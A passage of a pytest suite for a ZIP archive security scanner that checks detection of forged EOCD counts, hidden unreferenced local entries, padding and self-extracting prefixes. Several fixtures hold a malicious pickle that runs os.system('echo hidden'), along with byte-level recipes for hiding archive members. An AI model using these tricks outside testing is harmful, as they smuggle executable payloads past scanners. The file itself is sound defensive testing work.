            result = scanner.scan(current_path)

            assert result.success is False
            depth_issues = [i for i in result.issues if "depth" in i.message.lower()]
            assert len(depth_issues) >= 1
            assert depth_issues[0].severity == IssueSeverity.WARNING
            assert depth_issues[0].rule_code == "S410"
            assert "zip_depth_limit" in result.metadata["scan_outcome_reasons"]
        finally:
            for path in paths_to_delete:
                if os.path.exists(path):
                    os.unlink(path)

    def test_max_entries_limit_fails_closed_on_partial_scan(self, tmp_path: Path) -> None:
        """Entry-count truncation should make the archive scan unsuccessful."""
        archive_path = tmp_path / "many_entries.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        result = ZipScanner(config={"max_zip_entries": 1}).scan(str(archive_path))

        assert result.success is False
        assert any(
            "too many entries" in check.message.lower() for check in _failed_checks(result, "Entry Count Limit Check")
        )
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert result.metadata["analysis_incomplete"] is True
        assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]

    def test_max_entries_limit_preflight_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """EOCD entry counts should fail closed before ZipFile parses the central directory."""
        archive_path = tmp_path / "preflight_many_entries.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')

        _forbid_zipfile_open(monkeypatch, "entry-count preflight should stop before ZipFile construction")

        result = ZipScanner(config={"max_zip_entries": 1}).scan(str(archive_path))

        assert result.success is False
        assert result.has_errors is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert result.metadata["zip_entry_count_preflight"] == 2
        assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(
            check.rule_code == "S410"
            and check.details["entries"] == 2
            and (check.details["max_entries"] == 1)
            and (check.details["entry_count_source"] == "central_directory_preflight")
            for check in _failed_checks(result, "Entry Count Limit Check")
        )

    def test_central_directory_size_limit_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "oversized_directory.zip"
        directory_size = _write_single_member_zip(archive_path)

        _forbid_zipfile_open(monkeypatch, "directory-size preflight should stop before ZipFile construction")

        result = ZipScanner(config={"max_zip_central_directory_size": directory_size - 1}).scan(str(archive_path))

        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert any(
            check.rule_code == "S410"
            and check.details["central_directory_size"] == directory_size
            and (check.details["max_central_directory_size"] == directory_size - 1)
            for check in _failed_checks(result, "Central Directory Size Limit Check")
        )

    def test_central_directory_size_exact_limit_still_scans(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "directory_at_limit.zip"
        directory_size = _write_single_member_zip(archive_path)

        result = ZipScanner(config={"max_zip_central_directory_size": directory_size}).scan(str(archive_path))

        assert result.success is True
        assert not any(check.name == "Central Directory Size Limit Check" for check in result.checks)

    def test_central_directory_size_limit_cannot_be_raised(self) -> None:
        assert (
            ZipScanner.central_directory_size_limit(
                {"max_zip_central_directory_size": ZipScanner.DEFAULT_MAX_CENTRAL_DIRECTORY_SIZE * 2}
            )
            == ZipScanner.DEFAULT_MAX_CENTRAL_DIRECTORY_SIZE
        )

    def test_oversized_directory_with_valid_empty_eocd_fails_ambiguous_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "oversized_with_empty_eocd.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')

        archive_bytes = bytearray(archive_path.read_bytes())
        real_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert real_eocd_index >= 0
        fake_empty_eocd = b"PK\x05\x06" + (b"\x00" * 18)
        archive_bytes[real_eocd_index + 20 : real_eocd_index + 22] = len(fake_empty_eocd).to_bytes(2, "little")
        archive_bytes.extend(fake_empty_eocd)
        archive_path.write_bytes(archive_bytes)

        _forbid_zipfile_open(monkeypatch, "ambiguous oversized directories must fail before ZipFile construction")

        result = ZipScanner(config={"max_zip_central_directory_size": 1}).scan(str(archive_path))

        assert result.success is False
        assert _failed_checks(result, "Central Directory Size Limit Check")

    def test_max_entries_limit_forged_low_eocd_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """A low forged EOCD count must not hide additional central-directory records."""
        archive_path = tmp_path / "forged_low_count.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        archive_bytes = bytearray(archive_path.read_bytes())
        eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert eocd_index >= 0
        archive_bytes[eocd_index + 8 : eocd_index + 10] = (1).to_bytes(2, "little")
        archive_bytes[eocd_index + 10 : eocd_index + 12] = (1).to_bytes(2, "little")
        archive_path.write_bytes(archive_bytes)

        _forbid_zipfile_open(monkeypatch, "forged EOCD count must fail before ZipFile construction")

        result = ZipScanner(config={"max_zip_entries": 1}).scan(str(archive_path))

        assert result.success is False
        assert result.metadata["zip_entry_count_preflight"] == 2
        assert any(
            check.details["entry_count_source"] == "central_directory_preflight"
            for check in _failed_checks(result, "Entry Count Limit Check")
        )

    @pytest.mark.parametrize("forged_prefix_shift", [0, 1])
    def test_suffix_only_central_directory_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        forged_prefix_shift: int,
    ) -> None:
        archive_path = tmp_path / "suffix_only_directory.zip"
        archive_bytes, _, last_record_start, eocd_index = _two_member_zip(archive_path)
        _declare_last_zip_record(archive_bytes, last_record_start, eocd_index, prefix_shift=forged_prefix_shift)
        if forged_prefix_shift:
            safe_local_offset = int.from_bytes(archive_bytes[last_record_start + 42 : last_record_start + 46], "little")
            archive_bytes[last_record_start + 42 : last_record_start + 46] = (
                safe_local_offset - forged_prefix_shift
            ).to_bytes(4, "little")
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "suffix-only directories must fail before ZipFile construction"
        )

    def test_suffix_only_directory_with_corrupted_omitted_record_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "suffix_only_corrupted_directory.zip"
        archive_bytes, directory_start, last_record_start, eocd_index = _two_member_zip(archive_path)
        archive_bytes[directory_start : directory_start + 2] = b"XX"
        _declare_last_zip_record(archive_bytes, last_record_start, eocd_index)
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "unreferenced local entries must fail before ZipFile construction"
        )

    def test_suffix_only_directory_with_corrupted_omitted_record_metadata_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "suffix_only_corrupted_directory_metadata.zip"
        archive_bytes, directory_start, last_record_start, eocd_index = _two_member_zip(archive_path)
        archive_bytes[directory_start : directory_start + 4] = b"XXXX"
        archive_bytes[directory_start + 6 : directory_start + 8] = (101).to_bytes(2, "little")
        _declare_last_zip_record(archive_bytes, last_record_start, eocd_index)
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "unreferenced local entries must fail before ZipFile construction"
        )

    def test_suffix_only_directory_with_deleted_omitted_record_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "suffix_only_deleted_directory_record.zip"
        archive_bytes, directory_start, last_record_start, eocd_index = _two_member_zip(archive_path)
        del archive_bytes[directory_start:last_record_start]
        eocd_index -= last_record_start - directory_start
        last_record_start = directory_start
        _declare_last_zip_record(archive_bytes, last_record_start, eocd_index)
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "unreferenced local entries must fail before ZipFile construction"
        )

    def test_empty_directory_cannot_hide_unreferenced_local_entry(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "empty_directory_hides_local_entry.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')

        archive_bytes = bytearray(archive_path.read_bytes())
        original_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert original_eocd_index >= 0
        directory_size = int.from_bytes(archive_bytes[original_eocd_index + 12 : original_eocd_index + 16], "little")
        directory_start = original_eocd_index - directory_size
        del archive_bytes[directory_start:original_eocd_index]
        eocd_index = directory_start
        archive_bytes[eocd_index + 8 : eocd_index + 12] = b"\x00" * 4
        archive_bytes[eocd_index + 12 : eocd_index + 16] = b"\x00" * 4
        archive_bytes[eocd_index + 16 : eocd_index + 20] = eocd_index.to_bytes(4, "little")
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "empty forged directories must fail before ZipFile construction"
        )

    def test_deleted_omitted_record_with_local_padding_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "deleted_record_with_local_padding.zip"
        archive_bytes, directory_start, last_record_start, eocd_index = _two_member_zip(archive_path)
        safe_local_offset = int.from_bytes(archive_bytes[last_record_start + 42 : last_record_start + 46], "little")
        removed_size = last_record_start - directory_start
        del archive_bytes[directory_start:last_record_start]
        archive_bytes[safe_local_offset:safe_local_offset] = b"X"
        eocd_index = eocd_index - removed_size + 1
        last_record_start = directory_start + 1
        archive_bytes[last_record_start + 42 : last_record_start + 46] = (safe_local_offset + 1).to_bytes(4, "little")
        _declare_last_zip_record(archive_bytes, last_record_start, eocd_index)
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "padded hidden local entries must fail before ZipFile construction"
        )

    def test_force_zip64_streamed_entry_uses_local_descriptor_width(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "force_zip64_streamed.zip"
        archive_bytes, local_header = _streamed_zip64_member("safe.txt")
        archive_bytes[local_header + 18 : local_header + 26] = b"\x00" * 8
        archive_path.write_bytes(archive_bytes)

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_partial_zip64_streamed_entry_uses_64bit_descriptor_width(self, tmp_path: Path) -> None:
        archive_bytes, local_header = _streamed_zip64_member("archive/data/0")
        filename_size = int.from_bytes(archive_bytes[local_header + 26 : local_header + 28], "little")
        extra_size = int.from_bytes(archive_bytes[local_header + 28 : local_header + 30], "little")
        extra_start = local_header + 30 + filename_size
        assert archive_bytes[extra_start : extra_start + 2] == b"\x01\x00"
        assert int.from_bytes(archive_bytes[extra_start + 2 : extra_start + 4], "little") == 16

        del archive_bytes[extra_start + 12 : extra_start + 20]
        archive_bytes[extra_start + 2 : extra_start + 4] = (8).to_bytes(2, "little")
        archive_bytes[local_header + 18 : local_header + 26] = b"\x00" * 8
        archive_bytes[local_header + 28 : local_header + 30] = (extra_size - 8).to_bytes(2, "little")

        eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert eocd_index >= 0
        directory_offset = int.from_bytes(archive_bytes[eocd_index + 16 : eocd_index + 20], "little")
        archive_bytes[eocd_index + 16 : eocd_index + 20] = (directory_offset - 8).to_bytes(4, "little")

        archive_path = tmp_path / "partial-zip64-streamed.zip"
        archive_path.write_bytes(archive_bytes)

        assert not ZipScanner.requires_preflight_result(
            str(archive_path),
            ZipScanner.DEFAULT_MAX_ENTRIES,
            ZipScanner.central_directory_size_limit({}),
        )

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_force_zip64_streamed_entry_rejects_invalid_64bit_descriptor(self, tmp_path: Path) -> None:
        archive_bytes, local_header = _streamed_zip64_member("safe.txt")
        descriptor = archive_bytes.find(b"PK\x07\x08")
        assert descriptor >= 0
        archive_bytes[local_header + 18 : local_header + 26] = b"\x00" * 8
        archive_bytes[descriptor + 12 : descriptor + 16] = (1).to_bytes(4, "little")
        archive_path = tmp_path / "invalid-force-zip64-streamed.zip"
        archive_path.write_bytes(archive_bytes)

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert _failed_checks(result, "ZIP Central Directory Preflight")

    def test_streamed_descriptor_entry_with_padding_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_bytes = _padded_zip_with_hidden_payload(_NonSeekableBuffer(), zipfile.ZIP_DEFLATED)
        archive_path = tmp_path / "streamed_descriptor_padding.zip"
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "padded hidden streamed entries must fail before ZipFile construction"
        )

    def test_streamed_hidden_entry_with_out_of_window_padding_fails_closed(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        hidden_buffer = _NonSeekableBuffer()
        with zipfile.ZipFile(hidden_buffer, "w", compression=zipfile.ZIP_DEFLATED) as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')
        hidden_archive = hidden_buffer.getvalue()
        hidden_directory_start = hidden_archive.find(b"PK\x01\x02")
        assert hidden_directory_start > 0
        hidden_local_record = hidden_archive[:hidden_directory_start]

        safe_buffer = io.BytesIO()
        with zipfile.ZipFile(safe_buffer, "w") as archive:
            archive.writestr("safe.txt", "safe")

        archive_path = tmp_path / "streamed_hidden_entry_with_large_padding.zip"
        archive_path.write_bytes(hidden_local_record + (b"X" * 70_000) + safe_buffer.getvalue())

        with zipfile.ZipFile(archive_path) as archive:
            assert archive.namelist() == ["safe.txt"]

        _forbid_zipfile_open(monkeypatch, "out-of-window streamed entries must fail before ZipFile construction")

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert _has_failed_preflight_message(result, "streamed local entry cannot be bounded")

    @pytest.mark.parametrize(
        "compression",
        [zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED, zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA],
    )
    def test_suffix_only_directory_with_local_entry_padding_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        compression: int,
    ) -> None:
        archive_path = tmp_path / f"suffix_only_padded_entry_{compression}.zip"
        archive_bytes = _padded_zip_with_hidden_payload(archive_path, compression)
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "padded hidden entries must fail before ZipFile construction"
        )

    def test_suffix_only_directory_with_central_record_gap_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """Padding before the declared suffix must not hide an omitted central record."""
        archive_path = tmp_path / "suffix_only_central_gap.zip"
        archive_bytes, _directory_start, last_record_start, eocd_index = _two_member_zip(archive_path)
        archive_bytes[last_record_start:last_record_start] = b"X"
        eocd_index += 1
        last_record_start += 1
        _declare_last_zip_record(archive_bytes, last_record_start, eocd_index)
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "gapped suffix-only directories must fail before ZipFile construction"
        )

    def test_prefixed_zip_does_not_trigger_preceding_directory_false_positive(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "prefixed.zip"
        archive_bytes = io.BytesIO()
        with zipfile.ZipFile(archive_bytes, "w") as archive:
            archive.writestr("safe.txt", "safe")
        archive_path.write_bytes(b"SFX-STUB" + archive_bytes.getvalue())

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_sfx_local_header_near_match_with_invalid_crc_remains_clean(self, tmp_path: Path) -> None:
        archive_bytes = io.BytesIO()
        with zipfile.ZipFile(archive_bytes, "w") as archive:
            # A clock-derived timestamp can terminate the prefix's pickle PERSID operand.
            archive.writestr(zipfile.ZipInfo("safe.txt"), "safe")

        filename = b"launcher.bin"
        payload = b"ordinary self-extracting launcher bytes"
        local_header = bytearray(30)
        local_header[0:4] = b"PK\x03\x04"
        local_header[4:6] = (20).to_bytes(2, "little")
        local_header[18:22] = len(payload).to_bytes(4, "little")
        local_header[22:26] = len(payload).to_bytes(4, "little")
        local_header[26:28] = len(filename).to_bytes(2, "little")

        archive_path = tmp_path / "local_header_sfx_near_match.zip"
        archive_path.write_bytes(local_header + filename + payload + archive_bytes.getvalue())

        with zipfile.ZipFile(archive_path) as archive:
            assert archive.namelist() == ["safe.txt"]

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not result.issues
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_sfx_pickle_persistent_id_terminated_by_zip_timestamp(self, tmp_path: Path) -> None:
        path = tmp_path / "launcher.zip"
        with zipfile.ZipFile(path, "w") as archive:
            # The low byte of the DOS time is LF, terminating the launcher's PERSID.
            archive.writestr(zipfile.ZipInfo("safe.txt", (2026, 12, 25, 4, 8, 20)), "safe")
        path.write_bytes(b"PK\x03\x04launcher" + path.read_bytes())

        result = ZipScanner().scan(str(path))
        assert not _failed_checks(result, "ZIP Central Directory Preflight")
        assert any(issue.rule_code == "S212" and "PERSID" in issue.message for issue in result.issues)
        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME

    def test_large_archive_extra_data_record_before_directory_still_scans(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "archive_extra_data.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")

        archive_bytes = bytearray(archive_path.read_bytes())
        original_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert original_eocd_index >= 0
        directory_size = int.from_bytes(archive_bytes[original_eocd_index + 12 : original_eocd_index + 16], "little")
        directory_start = original_eocd_index - directory_size
        extra_payload = b"A" * (2 * 1024 * 1024)
        extra_record = b"PK\x06\x08" + len(extra_payload).to_bytes(4, "little") + extra_payload
        archive_bytes[directory_start:directory_start] = extra_record
        eocd_index = original_eocd_index + len(extra_record)
        archive_bytes[eocd_index + 16 : eocd_index + 20] = (directory_start + len(extra_record)).to_bytes(4, "little")
        archive_path.write_bytes(archive_bytes)

        with zipfile.ZipFile(archive_path) as archive:
            assert archive.namelist() == ["safe.txt"]

        tracked_archive = ReadTrackingBuffer(archive_path.read_bytes())
        assert ZipScanner._preflight_zip_directory(
            tracked_archive,
            ZipScanner.DEFAULT_MAX_ENTRIES,
            ZipScanner.DEFAULT_MAX_CENTRAL_DIRECTORY_SIZE,
        ) == (1, False)
        assert tracked_archive.bytes_read < 256 * 1024

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_archive_extra_data_record_count_is_bounded_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "many_archive_extra_records.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")

        archive_bytes = bytearray(archive_path.read_bytes())
        original_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert original_eocd_index >= 0
        directory_size = int.from_bytes(
            archive_bytes[original_eocd_index + 12 : original_eocd_index + 16],
            "little",
        )
        directory_start = original_eocd_index - directory_size
        extra_records = b"PK\x06\x08\x00\x00\x00\x00" * (zip_scanner_module._ZIP_MAX_ARCHIVE_EXTRA_DATA_RECORDS + 1)
        archive_bytes[directory_start:directory_start] = extra_records
        eocd_index = original_eocd_index + len(extra_records)
        archive_bytes[eocd_index + 16 : eocd_index + 20] = (directory_start + len(extra_records)).to_bytes(4, "little")
        archive_path.write_bytes(archive_bytes)

        _forbid_zipfile_open(monkeypatch, "archive-extra record floods must fail before ZipFile construction")

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert _has_failed_preflight_message(result, "too many ZIP archive extra data records")

    def test_optional_zip_guard_ignores_incidental_eocd_in_non_zip_file(self, tmp_path: Path) -> None:
        legacy_path = tmp_path / "legacy.pt"
        fake_eocd = struct.pack("<4s4H2LH", b"PK\x05\x06", 0, 0, 1, 1, 46, 0, 0)
        payload = b"legacy tensor payload" + fake_eocd
        legacy_path.write_bytes(payload)

        with open_preflighted_zip_handle(legacy_path, require_zip=False) as handle:
            assert handle.read() == payload

    def test_optional_zip_guard_preflights_prefixed_zip_entry_limit(self, tmp_path: Path) -> None:
        archive_bytes = io.BytesIO()
        with zipfile.ZipFile(archive_bytes, "w") as archive:
            archive.writestr("archive/data.pkl", b"payload")
            archive.writestr("archive/version", "3")

        archive_path = tmp_path / "prefixed.pt"
        archive_path.write_bytes(b"SFX-STUB" + archive_bytes.getvalue())

        with (
            pytest.raises(ZipPreflightRejected) as exc_info,
            open_preflighted_zip_handle(archive_path, {"max_zip_entries": 1}, require_zip=False),
        ):
            pass

        assert exc_info.value.result.metadata["zip_entry_count_preflight"] == 2
        assert any(
            check.name == "Entry Count Limit Check" and check.status == CheckStatus.FAILED
            for check in exc_info.value.result.checks
        )

    def test_archive_member_scan_reuses_open_archive_after_path_replacement(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "original.zip"
        replacement_path = tmp_path / "replacement.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")
        with zipfile.ZipFile(replacement_path, "w") as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo replacement"\ntR.')

        original_open = builtins.open

        def redirect_archive_reopen(file: Any, *args: Any, **kwargs: Any) -> Any:
            if isinstance(file, (str, os.PathLike)) and Path(file) == archive_path:
                file = replacement_path
            return original_open(file, *args, **kwargs)

        with zipfile.ZipFile(archive_path) as archive:
            monkeypatch.setattr(builtins, "open", redirect_archive_reopen)
            result = ZipScanner().scan_archive_members(str(archive_path), archive=archive)

        assert result.success is True
        assert not result.issues
        assert any(entry.get("path", "").endswith(":safe.txt") for entry in result.metadata["contents"])
        assert not any(entry.get("path", "").endswith(":payload.pkl") for entry in result.metadata["contents"])

    def test_empty_sfx_with_eocd_shaped_prefix_still_scans(self, tmp_path: Path) -> None:
        fake_eocd = struct.pack(
            "<4s4H2LH",
            b"PK\x05\x06",
            0,
            0,
            1,
            1,
            46,
            0,
            0,
        )
        archive_path = tmp_path / "empty-sfx.zip"
        archive_path.write_bytes(b"SFX-RUNTIME" + fake_eocd + b"MORE-RUNTIME" + b"PK\x05\x06" + (b"\x00" * 18))

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_sfx_with_local_header_shaped_runtime_prefix_still_scans(self, tmp_path: Path) -> None:
        fake_local_header = struct.pack(
            "<4s5H3L2H",
            b"PK\x03\x04",
            20,
            0,
            0,
            0,
            0,
            0,
            3,
            3,
            3,
            0,
        )
        archive_bytes = io.BytesIO()
        with zipfile.ZipFile(archive_bytes, "w") as archive:
            archive.writestr("safe.txt", "safe")

        archive_path = tmp_path / "local-header-sfx.zip"
        archive_path.write_bytes(
            b"SFX-RUNTIME" + fake_local_header + b"fooabc" + b"MORE-RUNTIME" + archive_bytes.getvalue()
        )

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_sfx_with_deflated_local_header_wrong_crc_still_scans(self, tmp_path: Path) -> None:
        compressor = zlib.compressobj(wbits=-15)
        compressed_payload = compressor.compress(b"abc") + compressor.flush()
        fake_local_header = struct.pack(
            "<4s5H3L2H",
            b"PK\x03\x04",
            20,
            0,
            zipfile.ZIP_DEFLATED,
            0,
            0,
            0,
            len(compressed_payload),
            3,
            3,
            0,
        )
        archive_bytes = io.BytesIO()
        with zipfile.ZipFile(archive_bytes, "w") as archive:
            archive.writestr("safe.txt", "safe")

        archive_path = tmp_path / "deflated-local-header-sfx.zip"
        archive_path.write_bytes(
            b"SFX-RUNTIME"
            + fake_local_header
            + b"foo"
            + compressed_payload
            + b"MORE-RUNTIME"
            + archive_bytes.getvalue()
        )

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_stored_member_ending_with_central_header_near_match_still_scans(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "central_header_near_match.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("payload.bin", b"ordinary payload" + b"PK\x01\x02" + (b"\x00" * 42))

        result = ZipScanner(config={ZIP_SECURITY_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["payload.bin"]}).scan(
            str(archive_path)
        )

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_stored_member_ending_with_foreign_central_directory_fragment_still_scans(self, tmp_path: Path) -> None:
        inner_archive = io.BytesIO()
        with zipfile.ZipFile(inner_archive, "w") as archive:
            archive.writestr("note.txt", "safe")
        inner_bytes = inner_archive.getvalue()
        inner_eocd_index = inner_bytes.rfind(b"PK\x05\x06")
        assert inner_eocd_index >= 0
        inner_directory_size = int.from_bytes(inner_bytes[inner_eocd_index + 12 : inner_eocd_index + 16], "little")
        inner_directory = inner_bytes[inner_eocd_index - inner_directory_size : inner_eocd_index]

        archive_path = tmp_path / "foreign_directory_fragment.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("blob.bin", b"harmless prefix" + inner_directory)

        result = ZipScanner(config={ZIP_SECURITY_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["blob.bin"]}).scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_stored_nested_zip_with_same_inner_and_outer_name_still_scans(self, tmp_path: Path) -> None:
        inner_archive = io.BytesIO()
        with zipfile.ZipFile(inner_archive, "w") as archive:
            archive.writestr("nested.zip", "safe")

        archive_path = tmp_path / "same_name_nested.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("nested.zip", inner_archive.getvalue())

        result = ZipScanner(config={ZIP_SECURITY_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["nested.zip"]}).scan(
            str(archive_path)
        )

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_nested_routing_rejects_over_entry_zip_before_specialized_probes(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "nested_over_entry.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        _forbid_zipfile_open(monkeypatch, "nested routing must reject before ZipFile construction")

        result = scan_nested_file(
            str(archive_path),
            {"max_zip_entries": 1, "cache_enabled": False},
        )

        assert result.scanner_name == "zip"
        assert result.success is False
        assert any(check.name == "Entry Count Limit Check" for check in result.checks)

    def test_nested_routing_honors_selection_before_zip_preflight(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "nested_selected_pickle.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        result = scan_nested_file(
            str(archive_path),
            {
                "scanners": ["pickle"],
                "max_zip_entries": 1,
                "cache_enabled": False,
            },
        )

        assert result.scanner_name == "scanner_selection"
        assert not any(check.name == "Entry Count Limit Check" for check in result.checks)
        assert any(
            check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == "zip"
            for check in result.checks
        )

    def test_nested_routing_honors_numpy_route_before_plain_zip_preflight(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "nested_selected_numpy.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        def fail_zip_preflight(*_args: Any, **_kwargs: Any) -> bool:
            raise AssertionError("unselected nested plain ZIP routes must not be preflighted")

        monkeypatch.setattr(ZipScanner, "requires_preflight_result", fail_zip_preflight)

        result = scan_nested_file(
            str(archive_path),
            {
                "scanners": ["numpy"],
                "max_zip_entries": 1,
                "cache_enabled": False,
            },
        )

        assert result.scanner_name == "scanner_selection"
        assert not any(check.name == "Entry Count Limit Check" for check in result.checks)
        assert any(
            check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == "zip"
            for check in result.checks
        )

    def test_eocd_signature_in_comment_does_not_create_forged_high_count_false_positive(
        self,
        tmp_path: Path,
    ) -> None:
        """A fake EOCD inside the legal archive comment must not override the real directory."""
        archive_path = tmp_path / "fake_eocd_comment.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", b"ok")

        archive_bytes = bytearray(archive_path.read_bytes())
        real_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert real_eocd_index >= 0
        eocd_fields = struct.unpack(
            "<4s4H2LH",
            archive_bytes[real_eocd_index : real_eocd_index + 22],
        )
        central_directory = bytes(archive_bytes[eocd_fields[6] : eocd_fields[6] + eocd_fields[5]])
        archive_bytes[real_eocd_index + 20 : real_eocd_index + 22] = (len(central_directory) + 22).to_bytes(
            2,
            "little",
        )
